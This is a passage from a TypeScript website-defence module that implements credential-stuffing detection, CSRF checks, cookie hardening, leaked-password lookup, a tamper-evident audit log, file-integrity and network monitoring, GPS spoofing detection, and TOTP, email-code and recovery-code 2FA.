      ? this.prune(this.failures, keys.account, now - CREDENTIAL_WINDOWS[input.kind]).length : 0;
    if (accountFailures >= 5) {
      this.alert(`CREDENTIAL GUARD ${input.kind} succeeded for account hash ${keys.hashed} ` +
        `after ${accountFailures} failures — check this account now`);
    }
    // Clear only this source pair on success; distributed failure history
    // for the account stays, so one good login cannot reset an attack.
    if (keys.pair) this.failures.delete(keys.pair);
  }
}

// Extract account + password-like fields from JSON or form bodies without
// logging them. Nested objects are searched shallowly (depth 4).
export function parseCredentialFields(body: string, contentType = ""):
  { account?: string; passwords: string[] } {
  const passwords: string[] = [];
  let account: string | undefined;
  const accountKeys = new Set(["email", "username", "user", "login", "account", "identifier", "clientid", "phone"]);
  const passwordKeys = new Set(["password", "newpassword", "passwordconfirmation", "confirmpassword",
    "currentpassword", "oldpassword", "passphrase"]);
  const visit = (value: unknown, depth: number) => {
    if (!value || typeof value !== "object" || depth > 4) return;
    for (const [rawKey, item] of Object.entries(value as Record<string, unknown>)) {
      const key = rawKey.toLowerCase().replace(/[^a-z0-9]/g, "");
      if (typeof item === "string" && item) {
        if (!account && accountKeys.has(key)) account = item.slice(0, 320);
        else if (passwordKeys.has(key) && !passwords.includes(item)) passwords.push(item.slice(0, 1024));
      } else visit(item, depth + 1);
    }
  };
  try {
    if (contentType.includes("json") || body.trim().startsWith("{") || body.trim().startsWith("[")) {
      visit(JSON.parse(body), 0);
    } else {
      visit(Object.fromEntries(new URLSearchParams(body)), 0);
    }
  } catch { /* unreadable body: upstream rejects it */ }
  return { account, passwords: passwords.slice(0, 3) };
}

const COMMON_PASSWORDS = new Set(["password", "password123", "123456789012", "qwertyuiop12",
  "letmein12345", "admin123456", "welcome1234", "changeme123", "iloveyou123", "football123",
  "sunshine123", "princess123", "dragon12345", "monkey12345", "shadow12345", "superman123"]);
export function passwordPolicyIssues(password: string,
  options: { account?: string; host?: string; minLength?: number } = {}): string[] {
  const issues: string[] = [];
  const minLength = options.minLength ?? 12;
  const lower = String(password || "").toLowerCase();
  if ([...String(password || "")].length < minLength) issues.push(`at least ${minLength} characters`);
  if (COMMON_PASSWORDS.has(lower)) issues.push("not a commonly used password");
  const context = [options.account?.split("@")[0], options.host?.split(":")[0]?.split(".")[0]]
    .map((v) => String(v || "").toLowerCase()).filter((v) => v.length >= 4);
  if (context.some((word) => lower.includes(word))) issues.push("not containing your account or site name");
  if (/^(.)\1+$/.test(password) || /^(?:0123456789|1234567890|abcdefghij|qwertyuiop)/.test(lower)) {
    issues.push("not a repeated or sequential pattern");
  }
  return issues;
}

// Cross-site state-changing request guard (CSRF defence in depth). Browsers
// send Sec-Fetch-Site / Origin; non-browser API clients with a bearer token
// and no cookie are not CSRF targets and are allowed through.
export function crossSiteDecision(input: { method?: string; path?: string;
  headers?: Record<string, string | string[] | undefined>; host?: string;
  trustedOrigins?: string[]; exemptPaths?: string[] }): { allow: boolean; reason?: string } {
  const method = String(input.method || "GET").toUpperCase();
  if (["GET", "HEAD", "OPTIONS"].includes(method)) return { allow: true };
  const path = normalizePath(input.path || "/");
  const exempt = input.exemptPaths ?? ["/webhook", "/callback", "/ipn"];
  if (exempt.some((prefix) => path.includes(normalizePath(prefix)))) return { allow: true };
  const headers = input.headers ?? {};
  const get = (name: string) => {
    const value = headers[name] ?? headers[name.toLowerCase()];
    return Array.isArray(value) ? value.join(",") : String(value ?? "");
  };
  const hasCookie = Boolean(get("cookie"));
  if (get("authorization") && !hasCookie) return { allow: true };
  const trusted = new Set((input.trustedOrigins ?? []).map((o) => o.toLowerCase().replace(/\/$/, "")));
  const origin = get("origin").trim();
  if (origin) {
    if (origin.toLowerCase() === "null") return { allow: false, reason: "null Origin on state-changing request" };
    try {
      const parsed = new URL(origin);
      const originText = `${parsed.protocol}//${parsed.host}`.toLowerCase();
      if (trusted.has(originText)) return { allow: true };
      if (input.host && parsed.host.toLowerCase() === input.host.toLowerCase()) return { allow: true };
      return { allow: false, reason: "cross-site Origin on state-changing request" };
    } catch { return { allow: false, reason: "unreadable Origin on state-changing request" }; }
  }
  const fetchSite = get("sec-fetch-site").trim().toLowerCase();
  if (fetchSite === "cross-site" || (fetchSite === "same-site" && hasCookie)) {
    return { allow: false, reason: `Sec-Fetch-Site ${fetchSite} on state-changing request` };
  }
  const referer = get("referer").trim();
  if (referer && hasCookie && input.host) {
    try {
      if (new URL(referer).host.toLowerCase() !== input.host.toLowerCase()) {
        return { allow: false, reason: "cross-site Referer on state-changing request" };
      }
    } catch { return { allow: false, reason: "unreadable Referer on state-changing request" }; }
  }
  return { allow: true };
}

// Add missing cookie protections without removing anything the site set.
export function hardenSetCookie(cookie: string, secure: boolean): string {
  let out = String(cookie || "");
  const name = out.split("=")[0]?.trim().toLowerCase() ?? "";
  const has = (attr: string) => new RegExp(`(?:^|;)\\s*${attr}(?:=|;|$)`, "i").test(out);
  if (!has("samesite")) out += "; SameSite=Lax";
  if (/samesite\s*=\s*none/i.test(out) && !has("secure")) out += "; Secure";
  else if (secure && !has("secure")) out += "; Secure";
  if (/(?:session|sid|auth|token|connect\.sid)/.test(name) && !has("httponly")) out += "; HttpOnly";
  return out;
}

export class Shield extends Defender {
  private tor = new Set<string>();
  private trapped = new Map<string, number>();
  private tried = new Map<string, { names: Set<string>; start: number }>();
  private http: typeof fetch;
  agent: AgentGuard;
  credentials: CredentialGuard;

  constructor(alert?: (m: string) => void, http: typeof fetch = fetch, agentOptions: AgentGuardOptions = {},
    credentialOptions: CredentialGuardOptions = {}) {
    super(alert);
    this.http = http;
    this.agent = new AgentGuard((m) => this.report(m), agentOptions);
    this.credentials = new CredentialGuard((m) => this.report(m), credentialOptions);
  }

  // Run at start-up and hourly. Keeps the old list if the download fails.
  async refreshTor(): Promise<void> {
    try {
      const res = await this.http(TOR_LIST,
        { signal: AbortSignal.timeout(5000), redirect: "error" } as RequestInit);
      if (!res.ok) return;
      const ips = (await res.text()).split("\n").map((s) => s.trim())
        .filter((s) => ipBytes(s)?.length === 4).slice(0, 100_000);
      if (ips.length) this.tor = new Set(ips);
    } catch { console.warn("[shield] Tor list update failed"); }
  }

  // Has this password appeared in a known breach? Only 5 characters of its hash are sent.
  // Returns false if the service is unreachable, so sign-ups keep working.
  async leakedPasswordStatus(password: string): Promise<"leaked" | "clean" | "unknown"> {
    const hash = createHash("sha1").update(password).digest("hex").toUpperCase();
    try {
      // Add-Padding hides the response-size side channel; padded entries
      // have count 0 and are ignored below.
      const res = await this.http(PWNED + hash.slice(0, 5), {
        signal: AbortSignal.timeout(3000), redirect: "error",
        headers: { "Add-Padding": "true" },
      } as RequestInit);
      if (!res.ok) return "unknown";
      const leaked = (await res.text()).split("\n").some((line) => {
        const [suffix, count] = line.trim().split(":");
        return suffix === hash.slice(5) && Number(count) > 0;
      });
      return leaked ? "leaked" : "clean";
    } catch { return "unknown"; }
  }
  async isLeakedPassword(password: string): Promise<boolean> {
    return (await this.leakedPasswordStatus(password)) === "leaked";
  }

  check(rawIp: string, url: string, now = Date.now(),
    meta: { method?: string; headers?: Record<string, string | string[] | undefined> } = {}): boolean {
    return this.checkRequest(rawIp, url, now, meta).allow;
  }

  checkRequest(rawIp: string, url: string, now = Date.now(),
    meta: { method?: string; headers?: Record<string, string | string[] | undefined> } = {}):
    AgentDecision & { trapped?: boolean } {
    const ip = rawIp.replace(/^::ffff:/, "");
    const path = normalizePath(url.split("?")[0]);
    const allowDecision: AgentDecision = { allow: true, action: "allow", score: 0, reasons: [] };
    if (this.isBlockedNetwork(ip)) {
      return { allow: false, action: "block", score: 100, reasons: ["operator blocked network"] };
    }
    if (this.isTrusted(ip)) return allowDecision;
    if ((this.trapped.get(ip) ?? 0) > now) {
      return { allow: false, action: "block", score: 100, reasons: ["trap block still active"], trapped: true };
    }
    if (TRAPS.test(path)) { // no real visitor asks for these
      this.trapped.set(ip, now + 24 * 3_600_000);
      this.report("Trap URL hit by " + ip);
      return { allow: false, action: "block", score: 100, reasons: ["trap URL"], trapped: true };
    }
    if (this.tor.has(ip) && SENSITIVE.test(path)) {
      return { allow: false, action: "block", score: 80, reasons: ["Tor exit node on sensitive page"] };
    }
    const decision = this.agent.observe({ ip, method: meta.method, url, headers: meta.headers, now });
    if (!decision.allow) return decision;
    if (!this.allow(ip, url, now)) {
      return { allow: false, action: "block", score: 100, reasons: ["probe or flood block"] };
    }
    return decision;
  }

  // Credential stuffing: one IP trying many different accounts.
  failedLogin(rawIp: string, account: string, now = Date.now()): void {
    const ip = rawIp.replace(/^::ffff:/, "");
    let t = this.tried.get(ip);
    if (!t || now - t.start > 3_600_000) t = { names: new Set(), start: now };
    t.names.add(accountHash(account));
    this.tried.set(ip, t);
    this.loginFailed(ip, account, now);
    if (t.names.size >= 4) this.trapped.set(ip, now + 3_600_000);
  }

  protect() {
    return (req: any, res: any, next: () => void) => {
      res.setHeader("Strict-Transport-Security", "max-age=31536000; includeSubDomains");
      res.setHeader("X-Content-Type-Options", "nosniff");
      res.setHeader("X-Frame-Options", "DENY");
      res.setHeader("Referrer-Policy", "strict-origin-when-cross-origin");
      res.setHeader("Permissions-Policy", "camera=(), microphone=(), geolocation=()");
      res.setHeader("Cross-Origin-Opener-Policy", "same-origin");
      res.setHeader("Cross-Origin-Resource-Policy", "same-site");
      res.setHeader("X-Permitted-Cross-Domain-Policies", "none");
      res.setHeader("Vary", "Sec-Fetch-Site, Origin");
      const url = req.originalUrl ?? req.url;
      const decision = this.checkRequest(req.ip, url, Date.now(),
        { method: req.method, headers: req.headers });
      if (decision.allow) {
        if (typeof res.once === "function") {
          res.once("finish", () => this.agent.recordResponse(req.ip, url, res.statusCode));
        }
        return next();
      }
      if (decision.retryAfterSeconds) res.setHeader("Retry-After", String(decision.retryAfterSeconds));
      res.statusCode = decision.action === "slow" ? 429 : 403;
      res.end(decision.action === "slow" ? "Too many requests" : "Blocked");
    };
  }
}

// ===== command =====
// Command layer for shield.ts: threat levels, lockdown, audit log, file integrity.

// Secret key for the log. Set LOG_KEY to a long random value kept out of your code.
const sign = (data: string) => {
  const key = process.env.LOG_KEY;
  if (!key || key.length < 32) throw new Error("Set LOG_KEY (32+ characters)");
  return createHmac("sha512", key).update(data).digest("hex");
};

// False if any line was edited, reordered or removed from the start or middle.
export function verifyLog(logFile = "defence.log"): boolean {
  let prev = "start";
  const lines = readFileSync(logFile, "utf8").trim().split("\n").filter(Boolean);
  if (!lines.length) return false;
  return lines.every((line) => {
    try {
      const { hash, ...entry } = JSON.parse(line);
      const expected = sign(JSON.stringify(entry));
      const same = typeof hash === "string" && hash.length === expected.length &&
        timingSafeEqual(Buffer.from(hash), Buffer.from(expected));
      const ok = entry.prev === prev && same;
      prev = hash;
      return ok;
    } catch { return false; }
  });
}

export type Level = "GREEN" | "AMBER" | "RED";
const HOUR = 3_600_000;
const sha = (data: string | Buffer) => createHash("sha256").update(data).digest("hex");

export class Command {
  shield: Shield;
  private events: number[] = [];
  private lastHash = "start";
  private baseline = new Map<string, string>();
  private watchedDirs = new Set<string>();
  private manualUntil = 0;
  private logFile: string;

  constructor(logFile = "defence.log", agentOptions: AgentGuardOptions = {},
    credentialOptions: CredentialGuardOptions = {}) {
    sign(""); // fail at start-up if LOG_KEY is missing
    this.logFile = logFile;
    try { // continue the chain after a restart
      const last = readFileSync(logFile, "utf8").trim().split("\n").pop();
      if (last) this.lastHash = JSON.parse(last).hash;
    } catch { /* no log yet */ }
    this.shield = new Shield((m) => this.record(m), fetch, agentOptions, credentialOptions);
  }

  // Each entry includes the previous entry's hash, so edits to old lines show up.
  record(msg: string, now = Date.now(), counts = true) {
    if (counts) this.events.push(now);
    if (this.events.length > 1000) this.events.shift();
    const entry = { time: new Date(now).toISOString(), msg, prev: this.lastHash };
    this.lastHash = sign(JSON.stringify(entry));
    appendFileSync(this.logFile, JSON.stringify({ ...entry, hash: this.lastHash }) + "\n");
    console.warn(`[${this.level(now)}] ${msg}`);
  }

  level(now = Date.now()): Level {
    const recent = this.events.filter((t) => now - t < HOUR).length;
    if (this.manualUntil > now || recent >= 20 || this.shield.agent.isSwarm(now)) return "RED";
    return recent >= 5 ? "AMBER" : "GREEN";
  }

  lockdown(minutes = 60) {
    this.manualUntil = Date.now() + minutes * 60_000;
    this.record(`Manual lockdown for ${minutes} min`);
  }

  // Take a snapshot of your files right after a clean deployment.
  snapshot(files: string[]) {
    for (const f of files) this.baseline.set(f, sha(readFileSync(f)));
  }

  private walk(dir: string, out: string[] = []): string[] {
    if (out.length >= 5000) return out;
    let entries;
    try { entries = readdirSync(dir, { withFileTypes: true }); } catch { return out; }
    for (const entry of entries) {
      if (entry.name === "node_modules" || entry.name === ".git") continue;
      const path = dir.replace(/\/$/, "") + "/" + entry.name;
      if (entry.isDirectory()) this.walk(path, out);
      else if (entry.isFile()) out.push(path);
      if (out.length >= 5000) break;
    }
    return out;
  }

  // Snapshot a whole folder (e.g. your web root) after a clean deployment.
  // New files appearing later — a classic persistence move — are reported.
  snapshotDirectory(dir: string) {
    this.watchedDirs.add(dir);
    for (const f of this.walk(dir)) {
      try { this.baseline.set(f, sha(readFileSync(f))); } catch { /* unreadable: skip */ }
    }
  }

  // Run every few minutes. Returns files changed, deleted or newly added.
  verifyFiles(): string[] {
    const bad = [...this.baseline].filter(([f, hash]) => {
      try { return sha(readFileSync(f)) !== hash; } catch { return true; }
    }).map(([f]) => f);
    for (const dir of this.watchedDirs) {
      for (const f of this.walk(dir)) if (!this.baseline.has(f)) bad.push("new file: " + f);
    }
    if (bad.length) {
      this.record(`FILES TAMPERED: ${bad.join(", ")}`);
      this.lockdown();
    }
    return bad;
  }

  // In RED, signup, password reset and checkout pause; admin is trusted IPs only.
  protect() {
    const inner = this.shield.protect();
    return (req: any, res: any, next: () => void) => inner(req, res, () => {
      const path = normalizePath(String(req.originalUrl ?? req.url).split("?")[0]);
      const ip = String(req.ip).replace(/^::ffff:/, "");
      const method = String(req.method || "GET").toUpperCase();
      const risky = /^\/(api\/)?(signup|register|password|checkout|admin)/.test(path) ||
        (method !== "GET" && method !== "HEAD" && AGENT_PERSISTENCE.test(path));
      if (risky && this.level() === "RED" && !this.shield.isTrusted(ip)) {
        res.statusCode = 503;
        return res.end("Temporarily unavailable");
      }
      next();
    });
  }
}

// ===== offline =====
// Offline / isolated network monitor (Linux). Alerts only; it blocks nothing.

export function usbDevices(dir = "/sys/bus/usb/devices"): string[] {
  const out: string[] = [];
  for (const d of readdirSync(dir)) {
    try {
      const read = (f: string) => readFileSync(`${dir}/${d}/${f}`, "utf8").trim();
      out.push(`${read("idVendor")}:${read("idProduct")}`);
    } catch { /* not a device */ }
  }
  return out;
}

// Neighbours this machine has recently talked to, as [ip, mac].
export function parseArp(text: string): [string, string][] {
  return text.trim().split("\n").slice(1).map((l) => l.split(/\s+/))
    .filter((c) => c.length > 3 && c[3] !== "00:00:00:00:00:00")
    .map((c) => [c[0], c[3].toLowerCase()]);
}

export function audit(usb: string[], arp: [string, string][],
  okUsb: Set<string>, okHosts: Map<string, string>): string[] {
  const alerts = usb.filter((id) => !okUsb.has(id)).map((id) => `Unknown USB device ${id}`);
  for (const [ip, mac] of arp) {
    const known = okHosts.get(ip);
    if (!known) alerts.push(`Unknown host ${ip} (${mac})`);
    else if (known !== mac) alerts.push(`MAC changed for ${ip}: possible impersonation`);
  }
  return alerts;
}

// ===== satnav =====
// Watches NMEA GGA sentences from a GPS receiver for jamming or spoofing signs.
type Fix = { t: number; lat: number; lon: number };

const degrees = (v: string, hemi: string) => {
  const n = Number(v), d = Math.floor(n / 100);
  return (d + (n - d * 100) / 60) * (hemi === "S" || hemi === "W" ? -1 : 1);
};

export function metres(a: Fix, b: Fix): number {
  const r = Math.PI / 180;
  const h = Math.sin(((b.lat - a.lat) * r) / 2) ** 2 +
    Math.cos(a.lat * r) * Math.cos(b.lat * r) * Math.sin(((b.lon - a.lon) * r) / 2) ** 2;
  return 12_742_000 * Math.asin(Math.sqrt(h));
}

export class SatNavGuard {
  private last?: Fix;
  private maxSpeed: number;
  constructor(maxSpeed = 70) { this.maxSpeed = maxSpeed; } // metres per second

  check(line: string): string[] {
    const m = line.trim().match(/^\$([^*]+)\*([0-9A-Fa-f]{2})$/);
    if (!m) return ["Malformed sentence"];
    const sum = [...m[1]].reduce((x, c) => x ^ c.charCodeAt(0), 0);
    if (sum !== parseInt(m[2], 16)) return ["Bad checksum"];
    const f = m[1].split(",");
    if (!f[0].endsWith("GGA")) return [];
    if (!Number(f[6])) return ["Fix lost: possible jamming or blocked sky"];

    const alerts: string[] = [];
    if (Number(f[7]) < 5) alerts.push(`Only ${Number(f[7])} satellites`);
    const s = f[1];
    const fix = {
      t: +s.slice(0, 2) * 3600 + +s.slice(2, 4) * 60 + +s.slice(4),
      lat: degrees(f[2], f[3]), lon: degrees(f[4], f[5]),
    };
    if (this.last) {
      let dt = fix.t - this.last.t;
      if (dt < -43_200) dt += 86_400; // passed midnight
      if (dt < 0) alerts.push("GPS time went backwards: possible spoofing");
      else if (metres(this.last, fix) > this.maxSpeed * Math.max(dt, 1) + 50) {
        alerts.push("Impossible position jump: possible spoofing");
      }
    }
    this.last = fix;
    return alerts;
  }
}

// ===== quantum =====
// HTTPS with quantum-resistant key exchange (X25519MLKEM768).
// Needs Node 22.20+ or 24.5+. Visitors without support still connect the classical way.

export function quantumReady(openssl = process.versions.openssl): boolean {
  const [major, minor] = openssl.split(".").map(Number);
  return major > 3 || (major === 3 && minor >= 5);
}

export function secureServer(app: any, keyFile: string, certFile: string) {
  if (!quantumReady()) throw new Error("Update Node: OpenSSL 3.5+ required");
  return createServer({
    key: readFileSync(keyFile),
    cert: readFileSync(certFile),
    minVersion: "TLSv1.3",
    ecdhCurve: "X25519MLKEM768:X25519",
  }, app);
}

// ===== index =====
// One entry point for the whole defence package.

type Options = {
  watchFiles?: string[];
  watchDirectories?: string[];
  trustedIps?: string[];
  trustedNetworks?: string[];
  blockedNetworks?: string[];
  offline?: { usb: string[]; hosts: Record<string, string> }; // Linux only
  gps?: NodeJS.ReadableStream; // NMEA text from your receiver
  logFile?: string;
  agentGuard?: AgentGuardOptions;
  credentialGuard?: CredentialGuardOptions;
};

export function startDefence(o: Options = {}) {
  const cmd = new Command(o.logFile, o.agentGuard, o.credentialGuard);
  for (const ip of o.trustedIps ?? []) cmd.shield.allowlist.add(ip);
  cmd.shield.trustedNetworks = [...(o.trustedNetworks ?? [])];
  cmd.shield.blockedNetworks = [...(o.blockedNetworks ?? [])];
  cmd.snapshot(o.watchFiles ?? []);
  for (const dir of o.watchDirectories ?? []) cmd.snapshotDirectory(dir);

  // Repeated sensor warnings are logged at most once an hour.
  const seen = new Map<string, number>();
  const sensor = (msg: string) => {
    const now = Date.now();
    if (now - (seen.get(msg) ?? 0) < 3_600_000) return;
    seen.set(msg, now);
    cmd.record(msg, now, false);
  };

  const every = (ms: number, job: () => unknown) => {
    const run = async () => {
      try { await job(); } catch (e) { sensor(`Check failed: ${(e as Error).message}`); }
    };
    void run();
    return setInterval(run, ms);
  };

  const timers = [
    every(3_600_000, () => cmd.shield.refreshTor()),
    every(300_000, () => cmd.verifyFiles()),
  ];
  if (o.offline) {
    const usb = new Set(o.offline.usb);
    const hosts = new Map(Object.entries(o.offline.hosts));
    timers.push(every(30_000, () => {
      const arp = parseArp(readFileSync("/proc/net/arp", "utf8"));
      audit(usbDevices(), arp, usb, hosts).forEach(sensor);
    }));
  }
  if (o.gps) {
    const guard = new SatNavGuard();
    createInterface({ input: o.gps }).on("error", () => sensor("GPS feed unavailable")).on("line", (l) => guard.check(l).forEach(sensor));
  }
  return { cmd, protect: cmd.protect(), stop: () => timers.forEach(clearInterval) };
}

// ===== checkout-safe: example for your own site code =====
// Safer version of checkout(). Adapt the Deps to your own database and mailer.
type Item = { id: string; qty: number };
type Cart = { items: Item[]; note?: string; next?: string };
type User = { id: string; email: string };
type Deps = {
  priceOf: (id: string) => Promise<number | undefined>; // from YOUR database, in cents
  createOrder: (order: object) => Promise<object>;
  sendMail: (to: string, order: object) => Promise<void>;
};

export function safeRedirect(next: string | undefined): string {
  const allowed = ["/thank-you", "/orders"];
  return next && allowed.includes(next) ? next : "/thank-you";
}

// `user` must come from the logged-in session, never from the cart.
export async function checkout(user: User, cart: Cart, deps: Deps) {
  if (!Array.isArray(cart.items) || cart.items.length === 0 || cart.items.length > 100) {
    throw new Error("Invalid cart");
  }
  let total = 0;
  for (const { id, qty } of cart.items) {
    if (!Number.isInteger(qty) || qty < 1 || qty > 100) throw new Error("Invalid quantity");
    const price = await deps.priceOf(id);
    if (price === undefined) throw new Error("Unknown item");
    total += price * qty;
  }
  const order = await deps.createOrder({
    user: user.id,
    total,
    note: String(cart.note ?? "").slice(0, 500), // escape this wherever it is displayed
    status: "pending", // set "paid" only from your payment provider's verified webhook
  });
  await deps.sendMail(user.email, order);
  return safeRedirect(cart.next);
}

// ===== MFA: authenticator-app codes (TOTP, RFC 6238) =====
export function totp(secret: string, step: number): string {
  let bits = "";
  for (const c of secret.toUpperCase().replace(/[^A-Z2-7]/g, "")) {
    bits += "ABCDEFGHIJKLMNOPQRSTUVWXYZ234567".indexOf(c).toString(2).padStart(5, "0");
  }
  const key = Buffer.from((bits.match(/.{8}/g) ?? []).map((b) => parseInt(b, 2)));
  const msg = Buffer.alloc(8);
  msg.writeBigUInt64BE(BigInt(step));
  const h = createHmac("sha1", key).update(msg).digest();
  return String((h.readUInt32BE(h[19] & 15) & 0x7fffffff) % 1_000_000).padStart(6, "0");
}


// ===== 2FA SECURITY: step-up, recovery codes, per-user assertions =====
// The MFA gate below is the owner's authenticator (TOTP) for admin areas.
// Per-user 2FA lives in your app (each user enrols their own authenticator
// or passkey); this layer lets your app *assert* "this user just passed
// 2FA" with an HMAC signature the proxy verifies, so a stolen session
// cookie alone cannot reach account/settings or plant persistence.
// TOTP is not phishing-resistant — passkeys/WebAuthn in the app are
// stronger; the assertion records which method was used.
export type EmailCodeOptions = {
  enabled?: boolean;              // owner/admin "email me a security code"
  expiryMinutes?: number;         // default 10, max 30
  maxAttempts?: number;           // guesses per code, default 5
  resendCooldownSeconds?: number; // default 60
  maxSendsPerHour?: number;       // per source IP, default 5
  webhookUrlEnv?: string;         // env: signed mail-delivery webhook URL
  webhookKeyEnv?: string;         // env: webhook HMAC key (optional but advised)
  ownerEmailEnv?: string;         // env: owner's email address
  allowUserMethod?: boolean;      // accept signed "email" user assertions too
};
export type TwoFactorOptions = {
  mode?: "enforce" | "monitor";
  userPaths?: string[];        // user areas requiring a fresh 2FA assertion
  freshMinutes?: number;       // step-up freshness window (default 10)
  sessionMinutes?: number;     // owner MFA cookie lifetime (default 60)
  assertionKeyEnv?: string;    // env var with assertion HMAC key
  methods?: string[];          // accepted methods (default totp/webauthn/recovery)
  emailCodes?: EmailCodeOptions;
};
export function signTwoFactorAssertion(key: string, userHash: string,
  method: string, ts: number): string {
  return createHmac("sha256", key)
    .update(`2fa.${userHash}.${method}.${ts}`).digest("hex");
}
export function verifyTwoFactorAssertion(key: string, input: {
  userHash?: string; method?: string; ts?: number; sig?: string;
  freshMinutes?: number; methods?: string[]; now?: number }): boolean {
  const now = input.now ?? Date.now();
  const freshMs = (input.freshMinutes ?? 10) * 60_000;
  if (!key || !input.userHash || !input.method || !input.ts || !input.sig) return false;
  if (!(input.methods ?? ["totp", "webauthn", "recovery"]).includes(input.method)) return false;
  if (Math.abs(now - input.ts) > freshMs) return false;
  const expected = signTwoFactorAssertion(key, input.userHash, input.method, input.ts);
  return input.sig.length === expected.length &&
    timingSafeEqual(Buffer.from(input.sig), Buffer.from(expected));
}

// ===== EMAIL SECURITY CODES (2FA by email, sent to the owner/user) =====
// A 6-digit code is generated here, stored only as an HMAC hash, expires
// in minutes, works once, and guessing/resending are capped. Delivery is
// through a signed webhook to YOUR mail provider/app (which actually
// sends the email) — this bot holds no mailbox and no mail password.
// Email is weaker than an authenticator/passkey (a taken-over inbox
// defeats it), so it sits alongside TOTP/passkeys, never as the only
// factor for admins. Codes and full addresses are never logged.
export function maskEmail(email: string): string {
  const [local, domain] = String(email || "").split("@");
  if (!local || !domain) return "your email";
  return local.slice(0, 1) + "***@" + domain;
}
export class EmailCodeStore {
  private key: string;
  private expiryMs: number;
  private maxAttempts: number;
  private challenges = new Map<string, { subject: string; purpose: string;
    hash: string; expires: number; attempts: number }>();
  constructor(key: string, options: EmailCodeOptions = {}) {
    if (!key || key.length < 16) throw new Error("EmailCodeStore needs a 16+ character key");
    this.key = key;
    this.expiryMs = Math.min(Math.max(options.expiryMinutes ?? 10, 1), 30) * 60_000;
    this.maxAttempts = Math.min(Math.max(options.maxAttempts ?? 5, 1), 10);
  }
  private digest(challengeId: string, subject: string, purpose: string, code: string) {
    return createHmac("sha256", this.key)
      .update(`email-code.${challengeId}.${subject}.${purpose}.${code}`).digest("hex");
  }
  issue(subject: string, purpose = "login", now = Date.now()):
      { code: string; challengeId: string; expiresAt: number } {
    // A fresh code invalidates any earlier code for the same subject+purpose.
    for (const [id, c] of this.challenges) {
      if (c.subject === subject && c.purpose === purpose) this.challenges.delete(id);
    }
    const code = String(randomInt(0, 1_000_000)).padStart(6, "0");
    const challengeId = randomBytes(16).toString("hex");
    const expiresAt = now + this.expiryMs;
    this.challenges.set(challengeId, { subject, purpose, expires: expiresAt,
      attempts: 0, hash: this.digest(challengeId, subject, purpose, code) });
    return { code, challengeId, expiresAt };
  }
  cancel(challengeId: string) { this.challenges.delete(challengeId); }
  get pending() { return this.challenges.size; }
  verify(challengeId: string, subject: string, purpose: string,
      code: string, now = Date.now()): boolean {
    const c = this.challenges.get(challengeId);
    if (!c || c.subject !== subject || c.purpose !== purpose) return false;
    if (now > c.expires || c.attempts >= this.maxAttempts) {
      this.challenges.delete(challengeId); return false;
    }
    c.attempts++;
    const clean = String(code || "").replace(/\D/g, "");
    const expected = Buffer.from(c.hash);
    const actual = Buffer.from(this.digest(challengeId, subject, purpose, clean));
    const ok = clean.length === 6 && actual.length === expected.length &&
      timingSafeEqual(actual, expected);
    if (ok || c.attempts >= this.maxAttempts) this.challenges.delete(challengeId);
    return ok; // one-time: replay refused
  }
}
export async function sendEmailSecurityCode(input: {
    to: string; code: string; expiresMinutes?: number; purpose?: string;
    webhookUrl?: string; webhookKey?: string; fetchImpl?: typeof fetch;
    now?: number }): Promise<{ sent: true; masked: string }> {
  const to = String(input.to || "").trim();
  if (!/^[^\s@]+@[^\s@]+\.[^\s@]+$/.test(to)) throw new Error("invalid email address");
  if (!/^\d{6}$/.test(input.code)) throw new Error("invalid security code");
  const urlText = input.webhookUrl ?? process.env.EMAIL_2FA_WEBHOOK_URL ?? "";
  let url: URL;
  try { url = new URL(urlText); } catch { throw new Error("email webhook URL not configured"); }
  const local = ["localhost", "127.0.0.1", "::1"].includes(url.hostname);
  if (url.protocol !== "https:" && !(local && url.protocol === "http:")) {
    throw new Error("email webhook must be https (http only for localhost testing)");
  }
  if (url.username || url.password) throw new Error("email webhook URL must not embed credentials");
  const expiresMinutes = Math.min(Math.max(input.expiresMinutes ?? 10, 1), 30);
  const body = JSON.stringify({ type: "xgo.email_security_code", to,
    subject: "Your Xgo security code",
    text: `Your Xgo security code is ${input.code}. It expires in ` +
      `${expiresMinutes} minutes and works once. If you did not ask for ` +
      "it, ignore this email and check your account.",
    code: input.code, expiresMinutes, purpose: input.purpose ?? "login" });
  const ts = String(input.now ?? Date.now());
  const key = input.webhookKey ?? process.env.EMAIL_2FA_WEBHOOK_KEY ?? "";
  const headers: Record<string, string> = { "content-type": "application/json",
    "x-xgo-timestamp": ts };
  if (key) headers["x-xgo-signature"] = "sha256=" +
    createHmac("sha256", key).update(ts + "." + body).digest("hex");
  const doFetch = input.fetchImpl ?? fetch;
  const res = await doFetch(url, { method: "POST", headers, body,
    signal: AbortSignal.timeout(10_000) });
  if (!res.ok) throw new Error("email delivery webhook refused the code (HTTP " + res.status + ")");
  return { sent: true, masked: maskEmail(to) };
}

// One-time recovery codes: generate once, show the user once, store only
// SHA-256 hashes (env MFA_RECOVERY_HASHES, comma-separated). Each code
// works exactly once per process; rotate the set after any use.
export function generateRecoveryCodes(count = 8):
  { codes: string[]; hashes: string[] } {
  const codes: string[] = [], hashes: string[] = [];
  for (let i = 0; i < Math.min(Math.max(count, 1), 20); i++) {
    const raw = randomBytes(8).toString("hex").toUpperCase();
    const code = raw.slice(0, 4) + "-" + raw.slice(4, 8) + "-" +
      raw.slice(8, 12) + "-" + raw.slice(12, 16);
    codes.push(code);
    hashes.push(createHash("sha256")
      .update(code.replace(/-/g, "")).digest("hex"));
  }
  return { codes, hashes };
}
export class RecoveryCodeStore {
  private hashes: Set<string>;
  private used = new Set<string>();
  constructor(hashes: string[] = []) {
    this.hashes = new Set(hashes.map((h) => h.trim().toLowerCase()).filter(Boolean));
  }
  get remaining() { return this.hashes.size - this.used.size; }
  verify(code: string): boolean {
    const normalised = String(code || "").toUpperCase().replace(/[^A-Z0-9]/g, "");
    if (normalised.length !== 16) return false;
    const hash = createHash("sha256").update(normalised).digest("hex");
    if (!this.hashes.has(hash) || this.used.has(hash)) return false;
    this.used.add(hash); // one-time: replay refused
    return true;
  }
}
// Checklist audit of 2FA settings you paste (own app settings, no secrets).
export function auditTwoFactorSettings(input: any):
  { ok: boolean; score: number;
    findings: { severity: "high" | "medium"; reason: string; fix: string }[] } {
  const text = (typeof input === "string" ? input : JSON.stringify(input ?? {}))
    .toLowerCase().slice(0, 262_144);
  const findings: { severity: "high" | "medium"; reason: string; fix: string }[] = [];
  const check = (present: RegExp, severity: "high" | "medium",
    reason: string, fix: string) => {
    if (!present.test(text)) findings.push({ severity, reason, fix });
  };
  if (/email/.test(text) && !/totp|authenticator|passkey|webauthn|security key/.test(text)) {
